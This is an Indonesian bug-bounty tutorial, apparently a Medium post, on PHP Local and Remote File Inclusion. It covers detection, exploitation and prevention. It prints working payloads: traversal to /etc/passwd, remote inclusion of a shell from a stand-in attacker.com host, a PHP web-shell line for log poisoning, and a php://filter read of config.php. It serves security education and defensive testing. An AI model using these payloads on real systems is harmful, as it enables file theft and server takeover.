# BUG-BOUNTY SERIES 15

- **Source URL:** https://medium.com/@krisnawhy300/bug-bounty-series-15-local-file-inclusion-lfi-remote-file-inclusion-rfi-24f0b6439760?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@krisnawhy300
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 14345)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### BUG-BOUNTY SERIES 15: Local File Inclusion (LFI) & Remote File Inclusion (RFI). Eksploitasi Akses File dalam Aplikasi Web

Dalam pengujian keamanan aplikasi web, salah satu kategori vulnerability yang cukup sering ditemukan terutama pada aplikasi berbasis server-side scripting seperti PHP adalah **File Inclusion**.

Pada series ini, kita akan membahas dua jenis utama dari kerentanan tersebut, yaitu:

- **Local File Inclusion (LFI)**
- **Remote File Inclusion (RFI)**

Keduanya berkaitan dengan bagaimana aplikasi memproses input pengguna dalam konteks pemanggilan file, dan bagaimana kesalahan dalam implementasi dapat membuka akses terhadap file sensitif bahkan eksekusi kode berbahaya.

### Konsep Dasar File Inclusion

Dalam banyak aplikasi web, terdapat mekanisme untuk memuat file secara dinamis. Contohnya:

include($\_GET\['page'\]);

Secara fungsional, mekanisme ini digunakan untuk:

- Routing halaman
- Modularisasi aplikasi
- Menampilkan konten dinamis

Namun, jika input tidak divalidasi dengan baik, attacker dapat memanipulasi parameter tersebut untuk mengakses file di luar yang seharusnya.

### Apa Itu Local File Inclusion (LFI)?

LFI adalah kerentanan yang memungkinkan attacker untuk membaca file lokal yang berada di dalam server.

File yang biasanya menjadi target:

- /etc/passwd
- config.php
- File log (access.log, error.log)
- File konfigurasi aplikasi

### Apa Itu Remote File Inclusion (RFI)?

RFI adalah kerentanan yang memungkinkan attacker untuk memuat file dari sumber eksternal (remote server).

Jika berhasil, attacker dapat:

- Menjalankan kode berbahaya dari server luar
- Meng-upload web shell
- Mendapatkan akses penuh ke sistem

Catatan:

RFI umumnya terjadi jika konfigurasi server mengizinkan:

allow\_url\_include = On

### Dampak LFI & RFI

Kedua vulnerability ini memiliki dampak serius, antara lain:

- Exposure file sensitif (credential, API key)
- Disclosure struktur aplikasi
- Remote Code Execution (terutama pada RFI)
- Eskalasi akses melalui chaining vulnerability
- Pengambilalihan server dalam skenario lanjutan

### Cara Menemukan LFI/RFI

### 1. Identifikasi Parameter Rentan

Perhatikan URL seperti:

?page=home

?file=index.php

?view=dashboard

Parameter tersebut berpotensi digunakan untuk include file.

### 2. Uji Payload LFI

Gunakan teknik directory traversal:

?page=../../../../etc/passwd

Jika file berhasil ditampilkan maka sistem rentan terhadap LFI

### 3. Uji RFI (Jika Dimungkinkan)

?page=http://attacker.com/shell.txt

Jika file remote berhasil dimuat maka sistem rentan terhadap RFI

### Teknik Eksploitasi Lanjutan

### 1. Directory Traversal

Menelusuri direktori hingga root:

../../../../

Digunakan untuk mengakses file di luar directory aplikasi.

### 2. Log Poisoning (LFI → RCE)

Langkah:

1. Inject payload ke log (User-Agent, dll)
2. Akses file log melalui LFI

Contoh payload:

\<?php system($\_GET\['cmd'\]); ?>

### 3. Wrapper Abuse (PHP)

Menggunakan wrapper seperti:

?page=php://filter/convert.base64-encode/resource=config.php

Digunakan untuk membaca file dalam bentuk encoded.

### 4. Chain Exploitation

LFI sering dikombinasikan dengan:

- File upload vulnerability
- Log poisoning
- Session hijacking

### Tools Pendukung

- **Burp Suite** → manipulasi request
- **ffuf / dirsearch** → mencari endpoint terkait file
- **Custom payload list** → untuk traversal dan wrapper

### Best Practice saat Testing

- Hindari membaca file sensitif secara berlebihan
- Fokus pada bukti kerentanan (PoC)
- Jangan mengeksekusi payload destruktif
- Ikuti aturan scope Bug Bounty

### Cara Mencegah LFI & RFI

### 1. Whitelisting File

Tentukan daftar file yang boleh diakses.

### 2. Hindari Dynamic Include

Jangan langsung menggunakan input user dalam fungsi include.

### 3. Validasi Path

Gunakan:

- realpath()
- basename()

Untuk membatasi akses file.

### 4. Nonaktifkan Remote Include

allow\_url\_include = Off

### 5. Isolasi File System

Gunakan sandbox atau container untuk membatasi akses.

### Insight Penting

LFI sering dianggap vulnerability “menengah”, namun dalam praktiknya:

- Sangat fleksibel untuk chaining
- Bisa berkembang menjadi RCE
- Sering ditemukan pada aplikasi legacy

### Kesimpulan Series 15

LFI dan RFI merupakan vulnerability yang berakar pada kesalahan dalam pengelolaan file dan input pengguna. Dengan pendekatan yang tepat, celah ini dapat berkembang dari sekadar file disclosure menjadi eksploitasi tingkat lanjut.

**“Akses file yang tidak terkontrol bukan hanya kebocoran data melainkan potensi kendali penuh terhadap sistem.”**
